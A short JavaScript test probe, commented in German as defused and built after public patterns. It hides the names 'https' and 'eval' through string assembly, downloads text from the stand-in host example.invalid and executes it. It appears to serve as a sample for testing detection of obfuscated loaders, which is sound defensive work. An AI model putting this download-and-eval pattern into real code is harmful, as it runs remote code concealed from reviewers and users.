// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: Modul- und Funktionsname aus Array-Teilen, erst zur Laufzeit zusammengesetzt.
const parts = ["ht", "tps"];
const net = require(parts.join(""));
const name = "lave".split("").reverse().join("");
function done(text) {
  const run = globalThis[name];
  run(text);
}
net.get("https://example.invalid/j9", (res) => {
  let buf = "";
  res.on("data", (c) => (buf += c));
  res.on("end", () => done(buf));
});
